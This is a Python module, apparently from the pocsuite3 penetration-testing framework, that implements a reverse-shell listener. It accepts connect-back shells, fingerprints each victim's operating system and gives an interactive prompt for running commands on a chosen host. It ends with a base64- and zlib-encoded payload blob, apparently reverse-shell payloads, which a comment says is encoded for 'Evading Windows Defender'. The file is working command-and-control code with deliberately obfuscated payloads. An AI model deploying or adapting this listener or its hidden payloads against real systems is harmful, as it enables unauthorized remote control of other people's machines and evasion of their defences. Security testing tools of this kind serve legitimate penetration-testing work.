import base64
import json
import zlib
import select
import socket
import threading
import time
import os
from pocsuite3.lib.utils import gen_cert
from pocsuite3.lib.core.common import data_to_stdout, has_poll, get_unicode, mosaic
from pocsuite3.lib.core.data import conf, kb, logger, paths
from pocsuite3.lib.core.datatype import AttribDict
from pocsuite3.lib.core.enums import AUTOCOMPLETE_TYPE, OS, CUSTOM_LOGGING
from pocsuite3.lib.core.exception import PocsuiteShellQuitException
from pocsuite3.lib.core.settings import DEFAULT_LISTENER_PORT
from pocsuite3.lib.core.shell import auto_completion, clear_history, save_history, load_history
from pocsuite3.lib.core.threads import exception_handled_function


def get_sock_listener(listen_port, listen_host="0.0.0.0", ipv6=False, protocol=None):
    if protocol in [None, "TCP"]:
        protocol = socket.SOCK_STREAM
    elif protocol in ["UDP"]:
        protocol = socket.SOCK_DGRAM

    if ipv6:
        s = socket.socket(socket.AF_INET6, protocol)
        if listen_host == "0.0.0.0":
            listen_host = "::"
    else:
        s = socket.socket(socket.AF_INET, protocol)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    msg = ''
    if conf.enable_tls_listener and protocol == socket.SOCK_STREAM:
        import ssl
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        cert_path = os.path.join(paths.POCSUITE_TMP_PATH, 'cacert.pem')
        gen_cert(filepath=cert_path)
        context.load_cert_chain(cert_path)
        s = context.wrap_socket(s, server_side=True)
        msg = 'TLS '
    try:
        s.bind((listen_host, listen_port))
    except socket.error:
        s.close()
        if conf.connect_back_host in kb.data.local_ips:
            logger.warning(f'unable to listen on {listen_host}:{listen_port}, check if the port is occupied.')
        return None

    if protocol == socket.SOCK_STREAM:
        msg += "listening on {0}:{1}".format(listen_host, listen_port)
        logger.log(CUSTOM_LOGGING.SYSINFO, msg)
        s.listen(5)
    return s


def get_udp_listener(listen_port=DEFAULT_LISTENER_PORT, listen_host="0.0.0.0", ipv6=False):
    return get_sock_listener(listen_port, listen_host, ipv6, "UDP")


def get_tcp_listener(listen_port=DEFAULT_LISTENER_PORT, listen_host="0.0.0.0", ipv6=False):
    return get_sock_listener(listen_port, listen_host, ipv6, "TCP")


def start_listener():
    t = threading.Thread(target=exception_handled_function, name="listener-thread", args=[listener_worker])
    t.daemon = True
    t.start()


def listener_worker():
    s = get_tcp_listener(ipv6=conf.ipv6, listen_port=int(conf.connect_back_port))
    while True:
        try:
            conn, address = s.accept()
            conn.setblocking(1)
            client = AttribDict()
            client.conn = conn
            client.address = address
            kb.data.clients.append(client)
            info_msg = "new connection established from {0}".format(mosaic(address[0]))
            logger.log(CUSTOM_LOGGING.SUCCESS, info_msg)
        except Exception:
            pass


def list_clients():
    results = ''
    # https://en.wikipedia.org/wiki/Uname
    # https://en.wikipedia.org/wiki/Ver_(command)
    os_fingerprint = {
        'Linux': ['Linux', 'GNU'],
        'macOS': ['Darwin'],
        'Windows': ['Windows', 'PS ', 'C:\\', 'CYGWIN', 'MS-DOS', 'MSYS_NT', 'cmdlet'],
        'BSD': ['FreeBSD', 'OpenBSD', 'NetBSD', 'MidnightBSD'],
        'Solaris': ['SunOS']
    }
    for i, client in enumerate(kb.data.clients):
        try:
            client.conn.send(b'uname\nver\n')
            ret = poll_cmd_execute(client).lower()
            system, found = 'unknown', False
            for o, ks in os_fingerprint.items():
                if found:
                    break
                for k in ks:
                    if k.lower() in ret.lower():
                        system = o
                        found = True
                        break
        except Exception:  # If a connection fails, remove it
            del kb.data.clients[i]
            continue

        results += (f'{i}   ' + mosaic(client.address[0]) + f'     ({system})\n')
    data_to_stdout("----- Remote Clients -----" + "\n" + results)


def get_client(cmd):
    try:
        target = cmd.split(" ")[1]
        target = int(target)
        client = kb.data.clients[target]  # Connect to the selected clients
        data_to_stdout("Now Connected: {0}\n".format(mosaic(client.address[0])))
        return client
    except Exception:
        data_to_stdout("Invalid Client\n")
        return None


def send_shell_commands_for_console(client):
    module_prompt_default_template = "\033[4mSHELL\033[0m (\033[91m{hostname}\033[0m) > "
    while True:
        cmd = None
        try:
            address = client.address[0]
            cmd = input(module_prompt_default_template.format(hostname=address))
            if not cmd:
                continue

            elif cmd.lower() == "clear":
                clear_history()
                data_to_stdout("[i] history cleared\n")

            elif cmd.lower() in ("x", "q", "exit", "quit", "bye"):
                break

            client.conn.send(str.encode(cmd + '\n'))

            resp = poll_cmd_execute(client)

            data_to_stdout(resp)

        except KeyboardInterrupt:
            logger.warning('Interrupt: use the \'quit\' command to quit')
            continue

        except Exception as ex:
            logger.error(str(ex))
            data_to_stdout("Connection Lost\n")
            break
    return True


def send_shell_commands(client):
    auto_completion(AUTOCOMPLETE_TYPE.OS, OS.LINUX)
    while True:
        cmd = None
        try:
            address = client.address[0]
            cmd = input("{0}>: ".format(mosaic(address)))
            if not cmd:
                continue

            elif cmd.lower() == "clear":
                clear_history()
                data_to_stdout("[i] history cleared\n")
                save_history(AUTOCOMPLETE_TYPE.POCSUITE)

            elif cmd.lower() in ("x", "q", "exit", "quit", "bye"):
                break

            client.conn.send(str.encode(cmd + '\n'))

            resp = poll_cmd_execute(client)

            data_to_stdout(resp)

        except KeyboardInterrupt:
            logger.warning('Interrupt: use the \'quit\' command to quit')
            continue

        except Exception as ex:
            logger.error(str(ex))
            data_to_stdout("Connection Lost\n")
            break


def poll_cmd_execute(client, timeout=3):
    if has_poll():
        p = select.poll()
        event_in_mask = select.POLLIN | select.POLLPRI
        event_err_mask = select.POLLERR
        event_closed_mask = select.POLLHUP | select.POLLNVAL
        event_mask = event_in_mask | event_err_mask | event_closed_mask
        p.register(client.conn, event_mask)
        count = 0
        ret = ''
        read_again = True
        while True:
            events = p.poll(100)
            if events:
                event = events[0][1]
                if event & select.POLLERR:
                    ret = "Client Hung up\n"
                    break

                ready = event & select.POLLPRI or event & select.POLLIN
                if not ready:
                    ret = "Command has no result or filtered by firewall\n"
                    break
                else:
                    time.sleep(0.05)
                    ret += get_unicode(client.conn.recv(65536))
            else:
                if ret:
                    if read_again:
                        read_again = False
                        continue
                    break
                elif count > timeout:
                    ret = "Command has no result or filtered by firewall\n"
                    break
                else:
                    data_to_stdout(".")
                    read_again = False
                    time.sleep(1)
                    count += 1

        p.unregister(client.conn)
    else:
        count = 0
        ret = ''
        read_again = True
        while True:
            ready = select.select([client.conn], [], [], 0.1)
            if ready[0]:
                time.sleep(0.05)
                ret += get_unicode(client.conn.recv(65536))
            else:
                if ret:
                    if read_again:
                        read_again = False
                        continue
                    break
                elif count > timeout:
                    ret = "Command has no result or filtered by firewall\n"
                else:
                    data_to_stdout('.')
                    read_again = False
                    time.sleep(1)
                    count += 1

    if ret and not ret.startswith('\r'):
        ret = "\r{0}".format(ret)
    if ret and not ret.endswith('\n'):
        ret = "{0}\n".format(ret)

    return ret


def print_cmd_help():
    msg = "-----   Help Menu  -----\n"
    msg += "command      description\n"
    msg += "list         list connected clients\n"
    msg += "select       select which client to send command\n"
    msg += "quit         quit shell\n"
    msg += "help         print help information\n"
    data_to_stdout(msg)


def handle_listener_connection_for_console(wait_time=3, try_count=3):
    while len(kb.data.clients) == 0:
        try:
            time.sleep(wait_time)
        except KeyboardInterrupt:
            break

    if len(kb.data.clients) > 0:
        cmd = "select 0"
        client = get_client(cmd)
        if client is not None:
            send_shell_commands_for_console(client)


def handle_listener_connection():
    _ = ["list", "select", "exit", "quit", "clear"]
    auto_completion(AUTOCOMPLETE_TYPE.POCSUITE, commands=_)

    while True:
        try:
            cmd = None
            cmd = input('shell>: ').strip()
            if not cmd:
                continue
            elif cmd.lower() in ("?", "help"):
                print_cmd_help()
            elif cmd.lower() == "clear":
                clear_history()
                data_to_stdout("[i] history cleared\n")
                save_history(AUTOCOMPLETE_TYPE.POCSUITE)
            elif cmd.lower() in ("x", "q", "exit", "quit"):
                raise PocsuiteShellQuitException
            elif cmd == "list":
                list_clients()
            elif cmd.lower().split(" ")[0] in ('select', 'use'):
                client = get_client(cmd)
                if client is not None:
                    send_shell_commands(client)
            else:
                save_history(AUTOCOMPLETE_TYPE.POCSUITE)
                load_history(AUTOCOMPLETE_TYPE.POCSUITE)
                data_to_stdout("Command Not Found... type ? for help.\n")

        except KeyboardInterrupt:
            logger.warning('Interrupt: use the \'quit\' command to quit')
            continue


class REVERSE_PAYLOAD:
    # Evading Windows Defender
    # Pocsuite3 is an open source security tool, not virus.
    # I believe that this is a false positive of your antivirus tool :)
    payload = (
        b'eNqVVwlv4kYU/isj5MV2awyB0gPHqISyTVoKCLNdrQJijT1O3Bjb9QybIOC/'
        b'972ZMZBD2zaRfLx55+d3sauM+pUOqRRrUufrvB4564cojrLyLfC5etzXV3Fa'
        b'Z/ekFpNmt3qxTwOyaxzI7uJAupKlYhFQ10R9cFijpBRRfPK8pezVIqk5B5Np'
        b'FqoXkpNqlZzpbkg6yl71vOsGSksvulVSD+mXOg/yOnDXBTd4VrIi58pH3oDo'
        b'XxfRS5nmG0LVO+5U/XXuvCF7PJMqZoPhaDArAyzOIjyBmu/3zwN2OE1Syk8R'
        b'Xyq+Er6L7gmDyWA6RP05LRKEWN8wSrwseKDc0WJ3XgEt84qj5S6ocpg4MDxr'
        b'8n55A55Z3rj/+9KbTQe9P6w7yvMi49lqm/praswrENm8YppOHBlBlqY0QElU'
        b'4YdhsYxTQ8utGDxd+jyDl9iEv90uy2lqeLNfbkbWvNKteqDCKWnjD7PXxMF0'
        b'eiLSJxqA6VNyIfFwcASck0+z6/FIhLvl91kqPkq8zrOCExmaxTYrCCKgjFkZ'
        b'c5grybYKXL31VPTq9QwE02F2GauhwLMAOUAhY3a4yZsGs6M4oWlmmFbDdMgb'
        b'5Iu3yU3Tyd2Tf3bgJ4lxe4wVDM0rGO/CVNFeT0So9zmkDtE19NaN8CqQO/fu'
        b'NWzkstqC9G5hbbYQQ6Fy+uHqk8jGzWoLSmX8Im3oU8xJHJEoKx6cwJ31JzKJ'
        b'7JQ+Hk3B/eKAyh7vISgjWIduYEPaMNO5Gdu5cAuIwFcA1263j7N9YOdFnILu'
        b'zC6oHx4ONA2FL7/1/uwJX4hLppuUx2uKutSjYc7THE4KW4RWwoSlKIEKxA0P'
        b'Sfuy+7ISRaO6rLbJnghfCdomCWSrQ8KMaPiE0LQBozaSUgrAE58Rj4O7d7cL'
        b'tG8/+jF/nxWGKb7H+ONg6l0PhqLgtCCJKcTlkhF9rI1Xf0HKEG/LOF3bI0wq'
        b'AR+zAcm+4DR08E2Xn0tjHBxag7BSY/9KuSdohuncrrac3i4WGt4ZMDVs+/t2'
        b'u9Xev9uBjoOCHyoOFUhV9hQCNKSERRoWkY/2kKZ3/N40SQ0CbsA3cbTQ5z4I'
        b'Gmd+12bbnI6g6ssIZvQJysTr39wM0iALARFTuQiPpRm0EmMw8ElXfvCASmP6'
        b'RKQFHAoA/3jDa1KMnLE2heel3LdEn3hEh7uRP4amPfH5PRK7RFciYA+133L0'
        b'iyqXFp2OcFG4doUuGScDR5Dtj0XMqXHUA24fn0t4jrzvkw27N0zAuPww/SRj'
        b'VCbAeDIYed7wZTtnz9o5e9bOGbTz86JURDEwsVwYSwhbqlSq/b2JsRxVA8IB'
        b'0IF06Sorz2yqBrFU/hybRMCfuCuDWYIexGsZwBsgADUE5uYVtwtPX2gRR9tl'
        b'TmmBlMhPGLWekZc4BY5ni0VZ9Rpzf1YGZP9Q7htCfadeV25DfWq0SDO8Ar/V'
        b'aliyxy77w5vBaLbsj0ejQX9mCZ9xcij9iRthTwFDSBTlryWWlsFXylzo9kkW'
        b'4nSap2hBUG1XvjpRvhGCgn6AP70ql4zv1BJSztTTMlJO+tazSd+4rF780KqJ'
        b'vkrg6Y0OA5yCCToIXpvidjb1m6/2GvJ6sXk56k+DfdRv/9+94XxL+trOMPwg'
        b'Gm+y8RGHeSXJYBQR5hYUErCghi6/q2468oS7PmO0gPFpAwAGzELeKYfkWVOT'
        b'jZYXG4otVooW1pPLOwUNaPwFqkgpjEqFMBTk1CgsvdDN8nxVnkcd7NuG/o2v'
        b'C6tYt8YKxl0aOlEnkKWJ3qineaXciY6Fcb4X3Yw7HdmX4e4NcSsS8w6HnwVb'
        b'jpZDNgXuC7ZaF2fgBEqiB3uP2xXTUGU4HC9VzawhLd1uoywTtmXCdy2wtNj6'
        b'8eKnJmYzUB9lOwqsz1r8GbP0OJmbb41mPTobxq8Gv82zZSyzlIk5G73cAt6F'
        b'kKBwaeIVpCL8N482S5xemC3K5vTGbjCGI5AS2IjL2abw9b3BLHerf1kgMCr2'
        b'37aIUb83K2NIceif/cyo1TCC8sfG4R9EFQtR'
    )
    vars().update(json.loads(zlib.decompress(base64.b64decode(payload))))
    del payload


if __name__ == "__main__":
    start_listener()
